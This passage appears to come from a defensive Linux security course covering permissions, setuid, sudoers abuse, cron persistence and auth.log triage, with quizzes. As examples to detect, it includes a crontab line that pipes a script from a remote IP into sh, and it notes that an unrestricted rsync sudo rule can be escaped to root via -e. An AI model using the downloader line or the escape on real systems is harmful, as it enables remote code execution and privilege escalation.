            "body": "$ ls -l /srv/deploy\ntotal 24\ndrwxr-x---  4 deploy webteam  4096 May 12 09:02 .\n-rw-r-----  1 deploy webteam  1832 May 12 09:02 app.conf\n-rwsr-xr-x  1 root   root    14256 May 11 17:40 <span class=\"hl\">deploy-helper</span>\n-rw-r--r--  1 deploy webteam   220 May 10 08:15 README\n$ stat -c '%A %U:%G %n' /srv/deploy/app.conf\n-rw-r----- deploy:webteam /srv/deploy/app.conf",
            "notes": "<p><span class=\"an\">Read</span><strong>app.conf</strong> is rw for deploy, read-only for webteam, invisible to others: and the parent directory's <code>drwxr-x---</code> means outsiders cannot even list the directory. <strong>deploy-helper</strong> is setuid root (<code>rws</code>): anyone who executes it runs with root's effective uid, which is why setuid binaries get audited.</p>"
          },
          "diagram": {
            "title": "How the kernel picks a permission triple",
            "svg": "<svg viewBox=\"0 0 720 200\" role=\"img\" xmlns=\"http://www.w3.org/2000/svg\"><rect x=\"270\" y=\"15\" width=\"180\" height=\"36\" fill=\"none\" stroke=\"hsl(217 28% 45%)\" stroke-width=\"1.4\"/><text x=\"360\" y=\"38\" text-anchor=\"middle\" fill=\"hsl(215 25% 86%)\" font-family=\"monospace\" font-size=\"13.5\">open(app.conf) uid=1042 gid=webteam</text><line x1=\"360\" y1=\"51\" x2=\"360\" y2=\"70\" stroke=\"hsl(217 28% 45%)\" stroke-width=\"1.4\"/><rect x=\"60\" y=\"70\" width=\"180\" height=\"46\" fill=\"none\" stroke=\"hsl(217 28% 45%)\" stroke-width=\"1.4\"/><text x=\"150\" y=\"90\" text-anchor=\"middle\" fill=\"hsl(215 25% 86%)\" font-family=\"monospace\" font-size=\"13\">uid == owner?</text><text x=\"150\" y=\"106\" text-anchor=\"middle\" fill=\"hsl(215 25% 86%)\" font-family=\"monospace\" font-size=\"13\">use owner bits rw-</text><rect x=\"270\" y=\"70\" width=\"180\" height=\"46\" fill=\"none\" stroke=\"hsl(142 76% 36%)\"/><text x=\"360\" y=\"90\" text-anchor=\"middle\" fill=\"hsl(142 76% 36%)\" font-family=\"monospace\" font-size=\"13\">gid in group?</text><text x=\"360\" y=\"106\" text-anchor=\"middle\" fill=\"hsl(215 25% 86%)\" font-family=\"monospace\" font-size=\"13\">use group bits r--</text><rect x=\"480\" y=\"70\" width=\"180\" height=\"46\" fill=\"none\" stroke=\"hsl(217 28% 45%)\" stroke-width=\"1.4\"/><text x=\"570\" y=\"90\" text-anchor=\"middle\" fill=\"hsl(215 25% 86%)\" font-family=\"monospace\" font-size=\"13\">otherwise</text><text x=\"570\" y=\"106\" text-anchor=\"middle\" fill=\"hsl(215 25% 86%)\" font-family=\"monospace\" font-size=\"13\">use other bits ---</text><line x1=\"360\" y1=\"70\" x2=\"160\" y2=\"70\" stroke=\"hsl(217 28% 45%)\" stroke-width=\"1.4\"/><line x1=\"360\" y1=\"70\" x2=\"360\" y2=\"70\" stroke=\"hsl(217 28% 45%)\" stroke-width=\"1.4\"/><line x1=\"360\" y1=\"70\" x2=\"560\" y2=\"70\" stroke=\"hsl(217 28% 45%)\" stroke-width=\"1.4\"/><text x=\"360\" y=\"160\" text-anchor=\"middle\" fill=\"hsl(215 25% 86%)\" font-family=\"monospace\" font-size=\"13\">-rw-r----- deploy:webteam → uid 1042 + gid webteam → read only</text></svg>"
          },
          "recall": "Permissions = owner, group, others (r=4, w=2, x=1). Folders need x to enter. Root setuid (rws) runs as root. Never use chmod 777.",
          "quiz": [
            {
              "q": "A member of webteam (who is not the deploy user) tries to edit app.conf (-rw-r----- deploy webteam). What can they do?",
              "o": [
                "Read and write app.conf because they are in the group",
                "Read app.conf, but not write to it, because the group bits are r-- only",
                "Neither read nor write because only deploy has access",
                "Execute app.conf as root"
              ],
              "a": 1,
              "why": "The middle three bits (r--) control group access, so webteam members can read app.conf but cannot modify it.",
              "d": {
                "0": "The group bits are r--, with no w (write) bit set.",
                "2": "Members of the owning group (webteam) do have read access.",
                "3": "There is no execute or setuid bit on app.conf, and it is owned by deploy, not root."
              }
            },
            {
              "q": "Why does deploy-helper (-rwsr-xr-x, owned by root) deserve a closer security review?",
              "o": [
                "The 's' means the file is encrypted and cannot be scanned",
                "The setuid bit means any local user who runs it executes with root privileges",
                "It is missing read permission for root",
                "It can only run over SSH"
              ],
              "a": 1,
              "why": "A root-owned setuid binary runs with root's effective UID no matter who launches it, so any bug inside can grant full root access.",
              "d": {
                "0": "The 's' stands for setuid (set user ID), not encryption.",
                "2": "The first group is rws, which includes read, write, and execute plus setuid for root.",
                "3": "File permission bits apply locally and have nothing to do with SSH."
              }
            },
            {
              "q": "A contractor account is not the owner and is not in webteam. They only need to read README. Which permission group controls their access to README?",
              "o": [
                "Owner bits (rw-)",
                "Other bits (r--), because neither owner nor group matches",
                "Group bits (r--)",
                "Root bits (rwx)"
              ],
              "a": 1,
              "why": "When a user is neither the file owner nor a member of the file's group, Linux falls through to the 'others' permission bits.",
              "d": {
                "0": "Owner bits only apply to the single user who owns the file.",
                "2": "Group bits only apply if the user belongs to the file's assigned group.",
                "3": "There is no separate 'root bits' triple in Unix permissions."
              }
            },
            {
              "q": "app.conf is world-readable (-rw-r--r--) on a host at private IP 10.0.4.11/24. A reviewer says, 'World-readable is fine because 10.x is not on the internet.' What is wrong with that claim?",
              "o": [
                "10.0.4.11 is actually a public IP address",
                "Linux permissions stop network packets, not local users",
                "A private IP only blocks direct public routing; any local user or compromised service on the host can still read the file",
                "World-readable files automatically get uploaded to DNS"
              ],
              "a": 2,
              "why": "Network routing and local filesystem permissions protect different boundaries. Any low-privilege account on 10.0.4.11 can still read a 644 config file.",
              "d": {
                "0": "10.0.0.0/8 is an RFC 1918 private address range.",
                "1": "Linux file permissions control local accounts and processes, not network packets.",
                "3": "File permissions never publish files to DNS."
              }
            }
          ]
        },
        {
          "id": "users",
          "title": "Users, sudo & privilege",
          "mins": 12,
          "puzzle": {
            "q": "An automated backup account is blocked from ever signing in at a keyboard, so the team assumes it cannot be abused. Later, an attacker exploits the backup app and takes over the entire server. How could an account that cannot sign in still take over?",
            "hint": "Think about what privileges the backup program itself was granted to copy every file on the server.",
            "answer": "Blocking keyboard login only stops someone from typing a password at a terminal. If that account is allowed to run powerful admin commands without a password, any compromised process using it can escalate to full control."
          },
          "analogy": {
            "model": "Think of a sudoers rule like a valet key: it lets someone drive your car only within strict limits, instead of handing them the master key to your whole house.",
            "breaks": "If the valet key lets someone run a Swiss-army-knife tool like rsync, find, or vim with any arguments as root, they can use built-in flags to break out and become root anyway."
          },
          "practice": {
            "worked": "Look at the artifact's sudo -l output: '(root) NOPASSWD: /usr/bin/rsync'. Step 1: Who can run it? svc_backup. Step 2: As whom? root, without typing a password. Step 3: Are arguments restricted? No. Because no arguments are listed after /usr/bin/rsync, any flag is permitted, including shell-escape flags like -e.",
            "step2": "Look at the /etc/passwd line for svc_backup. Which two fields tell you its numeric user ID and its home directory?",
            "step2sol": "Field 3 is the UID (998) and field 6 is the home directory (/var/backups).",
            "step3": "When svc_backup runs a command under NOPASSWD, which AAA step is skipped, and which two AAA steps still happen?",
            "step3sol": "Authentication (the sudo password prompt) is skipped. Authorization (checking sudoers policy) and accounting (logging the sudo command) still happen.",
            "blank": "In two short sentences, explain the difference between /etc/passwd and /etc/shadow, and why only root should be able to read /etc/shadow."
          },
          "critique": {
            "brief": "An admin hardened svc_backup by changing its shell to nologin, leaving its sudoers rule untouched. Spot why the hardening is incomplete.",
            "code": "# harden svc_backup - it can never log in again\nsvc_backup ALL=(root) NOPASSWD: /usr/bin/rsync\n$ usermod -s /usr/sbin/nologin svc_backup",
            "fix": "Changing the login shell only blocks interactive logins. If a scheduled job, script, or compromised service runs as svc_backup, it can still invoke sudo /usr/bin/rsync with arbitrary flags and escalate to root. Fix: tighten the sudoers rule to a specific root-owned wrapper script (or remove root sudo entirely if rsync only needs group read access)."
          },
          "intro": "<p>Linux tracks every user by a numeric <strong>UID</strong> (User ID), with <code>root</code> always at <strong>UID 0</strong>. Service accounts often have <code>/usr/sbin/nologin</code> as their shell, but that does not strip away <code>sudo</code> rights. Understanding <code>/etc/passwd</code>, <code>sudo -l</code>, and least privilege keeps small accounts from turning into root.</p>",
          "explain": "<div class=\"explain\"><h4>Where Linux stores account info</h4><ul><li><code>/etc/passwd</code>: world-readable list of accounts, showing username, UID, GID (group ID), home directory, and login shell. (Despite the name, modern Linux does not store password hashes here.)</li><li><code>/etc/shadow</code>: root-only file holding the actual password hashes and expiration settings.</li><li><code>/etc/sudoers</code> (and <code>/etc/sudoers.d/</code>): defines who can run which commands as root (or another user) via <code>sudo</code>.</li></ul><h4>Why wildcards and bare commands in sudoers are risky</h4><p>Writing <code>(root) NOPASSWD: /usr/bin/rsync</code> allows <strong>any arguments</strong> after <code>rsync</code>. Many standard Linux tools (like <code>rsync</code>, <code>tar</code>, <code>find</code>, <code>less</code>, and <code>python3</code>) have flags that execute arbitrary commands. Always lock down exact arguments or wrap the task in a root-owned script with fixed paths.</p><h4>Common traps</h4><ul><li><code>NOPASSWD</code> skips sudo's password re-check (authentication), while sudo still checks policy (authorization) and writes to the log (accounting).</li><li>Never assume <code>/usr/sbin/nologin</code> makes a service account harmless if it holds broad sudo rules.</li></ul></div>",
          "simple": {
            "title": "Sudo grants root, scoped",
            "svg": "<svg viewBox=\"0 0 720 140\" xmlns=\"http://www.w3.org/2000/svg\"><rect x=\"60\" y=\"45\" width=\"220\" height=\"50\" fill=\"none\" stroke=\"hsl(217 28% 45%)\" stroke-width=\"1.4\"/><text x=\"170\" y=\"76\" text-anchor=\"middle\" fill=\"hsl(215 25% 86%)\" font-family=\"monospace\" font-size=\"15\">USER</text><line x1=\"280\" y1=\"70\" x2=\"430\" y2=\"70\" stroke=\"hsl(142 76% 36%)\"/><text x=\"355\" y=\"60\" text-anchor=\"middle\" fill=\"hsl(142 76% 36%)\" font-family=\"monospace\" font-size=\"15\">NOPASSWD</text><rect x=\"430\" y=\"45\" width=\"230\" height=\"50\" fill=\"none\" stroke=\"hsl(142 76% 36%)\"/><text x=\"545\" y=\"76\" text-anchor=\"middle\" fill=\"hsl(142 76% 36%)\" font-family=\"monospace\" font-size=\"15\">ROOT CMD</text></svg>"
          },
          "artifact": {
            "caption": "sudo -l for svc_backup on app01",
            "type": "terminal",
            "body": "$ sudo -l -U svc_backup\nMatching Defaults entries: env_reset, secure_path=/usr/sbin:/usr/bin:/sbin:/bin\nUser svc_backup may run the following commands on app01:\n<span class=\"hl\">    (root) NOPASSWD: /usr/bin/rsync</span>\n$ id svc_backup\nuid=998(svc_backup) gid=998(svc_backup) groups=998(svc_backup)\n$ grep svc_backup /etc/passwd\nsvc_backup:x:998:998:Backup service account:/var/backups:/usr/sbin/nologin",
            "notes": "<p><span class=\"an\">Read</span><strong>NOPASSWD</strong> means no password prompt and nothing in the auth-failure trail to trip an alert. The entry names the binary but not its arguments, so <code>rsync -e 'sh -c ...'</code> launches an arbitrary command as root: and a <strong>nologin</strong> shell does not prevent sudo at all.</p>"
          },
          "recall": "UID 0 = root. /etc/passwd = account info, /etc/shadow = password hashes (root-only). nologin does not disable sudo; lock down sudo arguments.",
          "quiz": [
            {
              "q": "svc_backup has login shell /usr/sbin/nologin. Can a process running as svc_backup still gain root on app01?",
              "o": [
                "No: nologin disables sudo for that account completely",
                "Yes: sudo checks /etc/sudoers regardless of login shell, so the NOPASSWD rsync rule still applies",
                "Only if an admin first changes UID 998 to UID 0 in /etc/passwd",
                "No: UID 998 is below 1000, so it cannot run sudo"
              ],
              "a": 1,
              "why": "nologin only stops interactive shell logins. Sudo still honors /etc/sudoers whenever a process running as svc_backup calls it.",
              "d": {
                "0": "sudo does not require an interactive login shell to evaluate sudoers rules.",
                "2": "An account does not need UID 0 in /etc/passwd to escalate via sudo.",
                "3": "System accounts with UIDs under 1000 can still use sudo if listed in sudoers."
              }
            },
            {
              "q": "Is '(root) NOPASSWD: /usr/bin/rsync' the same as '(root) NOPASSWD: /usr/bin/rsync -a /srv/data /var/backups'?",
              "o": [
                "No: the short form allows any arguments, including flags that can run arbitrary shell commands as root",
                "Yes: sudo automatically blocks dangerous flags in rsync",
                "Yes: both rules only allow copying files to /var/backups",
                "No: the short form blocks all arguments so rsync cannot run at all"
              ],
              "a": 0,
              "why": "Omitting arguments in sudoers permits ANY arguments. Restricting exact flags and paths prevents abuse like rsync -e.",
              "d": {
                "1": "sudo does not know which flags inside rsync are dangerous; it only matches the command pattern you write.",
                "2": "Without explicit paths in sudoers, rsync can copy or overwrite any file on the system.",
                "3": "In sudoers, a bare binary path means 'any arguments allowed', not 'no arguments allowed'."
              }
            },
            {
              "q": "An auditor asks which username owns UID 998 and where its home directory is. Which file in the artifact proves this?",
              "o": [
                "/etc/shadow",
                "/etc/passwd, which maps svc_backup to UID 998 and home /var/backups",
                "/etc/sudoers",
                "/var/log/auth.log"
              ],
              "a": 1,
              "why": "/etc/passwd stores the mapping between usernames, UIDs, GIDs, home directories, and default shells.",
              "d": {
                "0": "/etc/shadow stores password hashes and aging fields, not UIDs or home paths.",
                "2": "/etc/sudoers defines privilege rules, not UIDs or home directories.",
                "3": "auth.log records login and sudo events, not the authoritative user table."
              }
            },
            {
              "q": "When svc_backup runs a command using NOPASSWD in sudoers, which AAA function is skipped?",
              "o": [
                "Authorization is skipped because root is always allowed",
                "Authentication is skipped for the re-prompt, while authorization and accounting still run",
                "Accounting is skipped because NOPASSWD commands are not logged",
                "Identification is skipped because sudo does not check the caller's UID"
              ],
              "a": 1,
              "why": "NOPASSWD waives sudo's password verification (authentication), but sudo still checks policy (authorization) and logs the run (accounting).",
              "d": {
                "0": "sudo still checks /etc/sudoers to verify the command is allowed (authorization).",
                "2": "sudo still logs NOPASSWD commands to auth.log (accounting).",
                "3": "sudo always identifies the calling user before checking which rules match."
              }
            }
          ]
        },
        {
          "id": "procs",
          "title": "Processes, services & persistence",
          "mins": 12,
          "puzzle": {
            "q": "An analyst spots a suspicious program running on a server at 3:05 AM, stops it, and closes the ticket. The next morning, the exact same program is running again. Why did stopping the running program not fix the problem?",
            "hint": "If you silence an alarm clock without turning off the daily schedule, what happens tomorrow?",
            "answer": "Stopping a running process only ends the current copy in memory. Attackers install scheduled tasks or startup services (persistence) so the computer automatically restarts it."
          },
          "analogy": {
            "model": "Think of persistence like a repeating alarm clock: hitting snooze (killing the process) silences it for now, but unless you delete the alarm (the cron job or systemd timer), it will ring again tomorrow.",
            "breaks": "Attackers rarely plant just one alarm. They often combine a cron job, an SSH authorized_key, and a systemd service so if you delete one, another brings them back."
          },
          "practice": {
            "worked": "Look at the highlighted crontab line: '0 3 * * * curl -s http://203.0.113.201/p.sh | sh'. Step 1: Schedule '0 3 * * *' means 03:00 every day. Step 2: Action = silently downloads a script from an external IP over unencrypted HTTP and pipes it straight into sh. Result: recurring remote code execution as the deploy user.",
            "step2": "The on-call engineer ran kill -9 on the curl/sh process at 03:05 and wants to close the ticket. Why will the problem come back tomorrow?",
            "step2sol": "Killing a running process does not edit the user's crontab. At 03:00 the next day, cron will run the exact same downloader line again.",
            "step3": "Compare the artifact's backup.timer and apt-daily.timer against the 03:00 cron line. What makes the cron line clearly suspicious?",
            "step3sol": "The systemd timers run local, known maintenance scripts. The 03:00 cron line downloads and executes code straight from an untrusted external IP address.",
            "blank": "Put these four incident steps in the right order and add a one-line reason for the order: (A) kill the running process, (B) preserve evidence/logs, (C) remove the cron entry, (D) investigate how the attacker got in."
          },
          "critique": {
            "brief": "Someone wrote a quick cleanup runbook for a compromised server. Spot the critical missing step.",
            "code": "RUNBOOK: clean compromised app01\n1. rm the suspicious crontab line\n2. kill -9 the running sh -c curl process\n3. block 203.0.113.201 at the firewall\n4. close ticket - host is clean",
            "fix": "Two big gaps: first, it deletes the crontab and kills the process before preserving evidence (like saving the script, logs, and checking for other persistence like SSH keys or systemd timers). Second, closing the ticket without finding the initial entry point means the attacker can simply break back in from a different IP."
          },
          "intro": "<p>Killing a suspicious process only stops it right now. Attackers survive reboots and kills using <strong>persistence</strong> mechanisms like <code>cron</code> jobs, <code>systemd</code> timers, or startup scripts. Real cleanup means finding and removing what keeps restarting the process, not just running <code>kill -9</code>.</p>",
          "explain": "<div class=\"explain\"><h4>Common Linux persistence spots</h4><ul><li><strong>Cron jobs</strong> (<code>crontab -l</code>, <code>/etc/crontab</code>, <code>/etc/cron.d/</code>): run commands on a time schedule (minute, hour, day, month, weekday). For example, <code>0 3 * * *</code> means 03:00 every day.</li><li><strong>systemd services &amp; timers</strong> (<code>systemctl list-timers</code>, <code>/etc/systemd/system/</code>): modern Linux's built-in service manager and scheduler.</li><li><strong>Shell startup files &amp; SSH keys</strong> (<code>~/.bashrc</code>, <code>~/.ssh/authorized_keys</code>): run commands on login or let attackers log back in silently.</li></ul><h4>How to spot a bad scheduled job</h4><p>Legitimate timers (like <code>apt-daily.timer</code> or <code>backup.timer</code>) run local scripts from standard paths. A red flag is a job that fetches code from a raw external IP and pipes it straight into a shell: <code>curl -s http://203.0.113.201/p.sh | sh</code>.</p><h4>Order of cleanup matters</h4><p>Before you wipe evidence, save the crontab, process list, and network connections. Then remove persistence, kill the running process, block the attacker's IP, and check how they got in to begin with.</p></div>",
          "simple": {
            "title": "Set once, runs forever",
            "svg": "<svg viewBox=\"0 0 720 140\" xmlns=\"http://www.w3.org/2000/svg\"><rect x=\"80\" y=\"45\" width=\"250\" height=\"50\" fill=\"none\" stroke=\"hsl(217 28% 45%)\" stroke-width=\"1.4\"/><text x=\"205\" y=\"76\" text-anchor=\"middle\" fill=\"hsl(215 25% 86%)\" font-family=\"monospace\" font-size=\"15\">CRON 03:00</text><line x1=\"330\" y1=\"70\" x2=\"450\" y2=\"70\" stroke=\"hsl(142 76% 36%)\"/><rect x=\"450\" y=\"45\" width=\"230\" height=\"50\" fill=\"none\" stroke=\"hsl(142 76% 36%)\"/><text x=\"565\" y=\"76\" text-anchor=\"middle\" fill=\"hsl(142 76% 36%)\" font-family=\"monospace\" font-size=\"15\">RUNS CODE</text></svg>"
          },
          "artifact": {
            "caption": "crontab -l + systemctl list-timers on app01",
            "type": "terminal",
            "body": "$ crontab -l\n# m h dom mon dow  command\n*/15 * * * * /usr/local/bin/sync-backups.sh\n<span class=\"hl\">0 3 * * * curl -s http://203.0.113.201/p.sh | sh</span>\n$ systemctl list-timers --no-pager | head -4\nNEXT                     LEFT  UNIT\nFri 2026-05-13 03:00:00  5h    backup.timer\nFri 2026-05-13 03:00:00  5h    apt-daily.timer\n$ ps aux | grep -E 'curl|sh -c' | grep -v grep\ndeploy  4102  0.0  0.1  8940  3020 ?  Ss  03:00  0:00 /bin/sh -c curl -s http://203.0.113.201/p.sh | sh",
            "notes": "<p><span class=\"an\">Read</span>The 03:00 cron line pipes a remote script straight into a shell: external code executing on a timer, the textbook persistence pattern. It reappears in <code>ps</code> as the <code>sh -c</code> wrapper cron spawns, so the process listing and the crontab corroborate each other. The systemd timers, by contrast, are packaged routine.</p>"
          },
          "diagram": {
            "title": "Where persistence hides on one host",
            "svg": "<svg viewBox=\"0 0 720 220\" role=\"img\" xmlns=\"http://www.w3.org/2000/svg\"><rect x=\"285\" y=\"20\" width=\"150\" height=\"40\" fill=\"none\" stroke=\"hsl(217 28% 45%)\" stroke-width=\"1.4\"/><text x=\"360\" y=\"45\" text-anchor=\"middle\" fill=\"hsl(215 25% 86%)\" font-family=\"monospace\" font-size=\"13.5\">app01 boot</text><line x1=\"360\" y1=\"60\" x2=\"120\" y2=\"110\" stroke=\"hsl(217 28% 45%)\" stroke-width=\"1.4\"/><line x1=\"360\" y1=\"60\" x2=\"290\" y2=\"110\" stroke=\"hsl(217 28% 45%)\" stroke-width=\"1.4\"/><line x1=\"360\" y1=\"60\" x2=\"450\" y2=\"110\" stroke=\"hsl(142 76% 36%)\"/><line x1=\"360\" y1=\"60\" x2=\"610\" y2=\"110\" stroke=\"hsl(217 28% 45%)\" stroke-width=\"1.4\"/><rect x=\"40\" y=\"110\" width=\"170\" height=\"50\" fill=\"none\" stroke=\"hsl(217 28% 45%)\" stroke-width=\"1.4\"/><text x=\"125\" y=\"132\" text-anchor=\"middle\" fill=\"hsl(215 25% 86%)\" font-family=\"monospace\" font-size=\"13\">systemd units</text><text x=\"125\" y=\"148\" text-anchor=\"middle\" fill=\"hsl(215 25% 86%)\" font-family=\"monospace\" font-size=\"13\">/etc/systemd/system</text><rect x=\"240\" y=\"110\" width=\"150\" height=\"50\" fill=\"none\" stroke=\"hsl(217 28% 45%)\" stroke-width=\"1.4\"/><text x=\"315\" y=\"132\" text-anchor=\"middle\" fill=\"hsl(215 25% 86%)\" font-family=\"monospace\" font-size=\"13\">systemd timers</text><text x=\"315\" y=\"148\" text-anchor=\"middle\" fill=\"hsl(215 25% 86%)\" font-family=\"monospace\" font-size=\"13\">backup.timer</text><rect x=\"420\" y=\"110\" width=\"150\" height=\"50\" fill=\"none\" stroke=\"hsl(142 76% 36%)\"/><text x=\"495\" y=\"132\" text-anchor=\"middle\" fill=\"hsl(142 76% 36%)\" font-family=\"monospace\" font-size=\"13\">user crontab</text><text x=\"495\" y=\"148\" text-anchor=\"middle\" fill=\"hsl(215 25% 86%)\" font-family=\"monospace\" font-size=\"13\">0 3 * * * curl | sh</text><rect x=\"600\" y=\"110\" width=\"100\" height=\"50\" fill=\"none\" stroke=\"hsl(217 28% 45%)\" stroke-width=\"1.4\"/><text x=\"650\" y=\"132\" text-anchor=\"middle\" fill=\"hsl(215 25% 86%)\" font-family=\"monospace\" font-size=\"13\">rc files</text><text x=\"650\" y=\"148\" text-anchor=\"middle\" fill=\"hsl(215 25% 86%)\" font-family=\"monospace\" font-size=\"13\">.bashrc etc</text></svg>"
          },
          "recall": "Killing a process stops it now; removing persistence (cron, systemd, SSH keys) keeps it gone. Save evidence before wiping.",
          "quiz": [
            {
              "q": "During triage you find '0 3 * * * curl -s http://203.0.113.201/p.sh | sh' in deploy's crontab. What is the exact risk?",
              "o": [
                "The server will run out of disk space from curl logs",
                "A remote script is downloaded and executed as deploy every day at 03:00 (recurring code execution)",
                "It only updates system packages from Debian",
                "It is harmless because curl only reads web pages"
              ],
              "a": 1,
              "why": "Piping curl output into sh executes whatever code the external server sends, every day at 03:00, under the deploy account.",
              "d": {
                "0": "Disk usage is not the threat; running untrusted remote code is.",
                "2": "Standard package updates come from signed distro repositories, not a raw IP piped to sh.",
                "3": "The '| sh' at the end executes the downloaded text as shell commands."
              }
            },
            {
              "q": "On-call kills the running '/bin/sh -c curl' process at 03:05 and wants to close the ticket. Why is the incident not over?",
              "o": [
                "The cron entry is still there and will re-run the downloader at 03:00 tomorrow",
                "systemd will automatically restart any killed curl command",
                "kill -9 never stops shell scripts on Linux",
                "The firewall will reopen the process after reboot"
              ],
              "a": 0,
              "why": "Killing one process instance does not remove the scheduled crontab line that launches it every night.",
              "d": {
                "1": "This job was launched by cron, not managed as a restarting systemd service.",
                "2": "kill -9 terminates the current process immediately, but it cannot delete the cron schedule.",
                "3": "Firewalls filter network packets; they do not start local processes."
              }
            },
            {
              "q": "What sets the 03:00 crontab line apart from routine timers like backup.timer and apt-daily.timer?",
              "o": [
                "Cron is deprecated and always means malware",
                "It fetches and executes code from an external IP over HTTP rather than running a vetted local task",
                "It runs at 03:00, and legitimate jobs never run at night",
                "backup.timer runs as root while cron never can"
              ],
              "a": 1,
              "why": "Downloading and executing unverified code from a raw external IP is a classic attacker persistence pattern.",
              "d": {
                "0": "Cron is widely used for legitimate backups and maintenance.",
                "2": "Many legitimate backups and updates are scheduled at night during low traffic.",
                "3": "Both cron and systemd timers can run as root or regular users."
              }
            },
            {
              "q": "Before the firewall block applies, tcpdump shows '10.0.4.11.40122 > 203.0.113.201.80: Flags [P.], seq 1:118'. What is happening right then?",
              "o": [
                "The connection is still trying to start a TCP handshake",
                "An established TCP connection to port 80 is sending 117 bytes of HTTP request payload to fetch the script",
                "The server rejected the connection with a reset",
                "DNS is resolving the IP address"
              ],
              "a": 1,
              "why": "The [P.] (PSH-ACK) flag with seq 1:118 means the handshake succeeded and 117 bytes of application data (the HTTP GET for p.sh) are moving.",
              "d": {
                "0": "Handshake packets use [S] and [S.], not [P.] with payload bytes.",
                "2": "A reset uses the [R] flag.",
                "3": "The destination is already a numeric IP on port 80 (HTTP), not port 53 (DNS)."
              }
            }
          ]
        },
        {
          "id": "logs",
          "title": "Linux logs & evidence",
          "mins": 10,
          "puzzle": {
            "q": "A server records 5,000 failed login attempts from automated bots overnight. An analyst skims the top of the log, labels it 'normal internet noise,' and closes the alert, missing a real break-in hidden in the middle. What single event did they fail to search for?",
            "hint": "Failed guesses are noise. What is the opposite of a failed login?",
            "answer": "A single successful login buried inside thousands of failures. When reviewing logs, always filter for successes and unusual times or locations, not just high volume."
          },
          "analogy": {
            "model": "Think of auth.log like a building's keycard log: hundreds of people accidentally bumping the reader is noise, but one unknown badge unlocking the server room at midnight is your incident.",
            "breaks": "If an intruder becomes root on the server, they can edit or delete local log files on that machine. A paper ledger sitting inside the unlocked room is not safe unless copies are mailed offsite in real time."
          },
          "practice": {
            "worked": "Scan the artifact log lines in order. Step 1: At 23:41, 198.51.100.24 tries invalid users (postgres, admin) -> routine scan noise. Step 2: At 23:44:59, deploy logs in with publickey from internal IP 10.0.0.23 -> normal admin activity. Step 3: At 00:07:44, deploy logs in with a PASSWORD from 198.51.100.24 -> real compromise!",
            "step2": "deploy normally logs in using an SSH key from 10.0.0.23. Name two things about the 00:07:44 line that break that normal baseline.",
            "step2sol": "1) The authentication method changed from publickey to password. 2) The source IP is 198.51.100.24, the exact external IP that was brute-forcing accounts earlier.",
            "step3": "Before an on-call engineer restarts services or cleans db01, what should you do with /var/log/auth.log first and why?",
            "step3sol": "Copy auth.log to a central collector or read-only evidence store immediately (and record its SHA-256 hash). Anyone with root on db01 can alter or delete local logs.",
            "blank": "Write a 3-line timeline of the db01 artifact: (1) background scanning, (2) normal login, (3) compromise, citing the timestamp and IP for each."
          },
          "critique": {
            "brief": "An admin added a cron job on db01 to keep disk space tidy. Spot the serious problem for security investigations.",
            "code": "# /etc/cron.d/log-tidy on db01\n30 2 * * * root find /var/log -name 'auth.log*' -mtime +7 -delete\n# note: \"keeps a week, keeps the disk clean\"",
            "fix": "Deleting auth.log files after only 7 days destroys forensic evidence. Most breaches are discovered weeks or months later, not within 7 days. Fix: forward logs continuously to a central log server with proper retention (90+ days) and use standard logrotate with compression instead of deleting after a week."
          },
          "intro": "<p>Logs are how you reconstruct what actually happened during an incident. On Linux, <code>/var/log/auth.log</code> records every SSH login, failed password, and <code>sudo</code> command. The trick is telling normal background scanner noise apart from the one line where an attacker actually got in, and copying logs off-host before they can be altered.</p>",
          "explain": "<div class=\"explain\"><h4>Separating noise from a real breach</h4><p>Any internet-facing SSH server gets thousands of <code>Invalid user</code> and <code>Failed password</code> lines every day. That is background scanning noise. An incident starts when you see a <strong>success</strong> (<code>Accepted password</code> or <code>Accepted publickey</code>) from an unexpected IP, at an unusual time, or using an unexpected login method.</p><h4>Key details to check on every auth.log line</h4><ul><li><strong>Timestamp</strong>: build an exact timeline of what happened first and what followed.</li><li><strong>Source IP</strong>: compare against known internal/VPN IPs (like <code>10.0.0.23</code>) vs. external scanner IPs (like <code>198.51.100.24</code>).</li><li><strong>Method</strong>: if an account normally uses <code>publickey</code> (something you have) and suddenly logs in with <code>password</code> (something you know), that is a major red flag.</li></ul><h4>Preserving evidence</h4><p>Once an attacker gains root, local files in <code>/var/log</code> can be wiped or altered. Always ship logs to a <strong>central off-host log server (SIEM)</strong> in real time, and copy local evidence off-host before running cleanup commands.</p></div>",
          "simple": {
            "title": "Evidence lives off-host",
            "svg": "<svg viewBox=\"0 0 720 140\" xmlns=\"http://www.w3.org/2000/svg\"><rect x=\"80\" y=\"45\" width=\"250\" height=\"50\" fill=\"none\" stroke=\"hsl(217 28% 45%)\" stroke-width=\"1.4\"/><text x=\"205\" y=\"76\" text-anchor=\"middle\" fill=\"hsl(215 25% 86%)\" font-family=\"monospace\" font-size=\"15\">auth.log</text><line x1=\"330\" y1=\"70\" x2=\"450\" y2=\"70\" stroke=\"hsl(142 76% 36%)\"/><text x=\"390\" y=\"60\" text-anchor=\"middle\" fill=\"hsl(142 76% 36%)\" font-family=\"monospace\" font-size=\"15\">SHIP</text><rect x=\"450\" y=\"45\" width=\"230\" height=\"50\" fill=\"none\" stroke=\"hsl(142 76% 36%)\"/><text x=\"565\" y=\"76\" text-anchor=\"middle\" fill=\"hsl(142 76% 36%)\" font-family=\"monospace\" font-size=\"15\">COLLECTOR</text></svg>"
          },
          "artifact": {
            "caption": "/var/log/auth.log: one night on db01",
            "type": "log",
            "body": "May 12 23:41:02 db01 sshd[8810]: Invalid user postgres from 198.51.100.24 port 33061\nMay 12 23:41:05 db01 sshd[8810]: Failed password for invalid user postgres from 198.51.100.24 port 33061 ssh2\nMay 12 23:41:31 db01 sshd[8812]: Failed password for root from 198.51.100.24 port 33062 ssh2\nMay 12 23:44:59 db01 sshd[8831]: Accepted publickey for deploy from 10.0.0.23 port 44190 ssh2\nMay 13 00:02:17 db01 sudo: deploy : TTY=pts/2 ; PWD=*** ; USER=root ; COMMAND=/usr/bin/apt update\n<span class=\"hl\">May 13 00:07:44 db01 sshd[8901]: Accepted password for deploy from 198.51.100.24 port 33901 ssh2</span>",
            "notes": "<p><span class=\"an\">Read</span>198.51.100.24 throws failures at postgres and root, goes quiet at 23:41: then returns at 00:07 with a successful <strong>password</strong> login to deploy, an account whose normal sessions use publickey from 10.0.0.23. Password auth for a key-only service account, from the same IP that was scanning, is the state change worth escalating; the sudo apt update line is routine by comparison.</p>"
          },
          "recall": "Failed logins from scanners are noise; unexpected 'Accepted' lines are incidents. Ship logs off-host before anyone with root can erase them.",
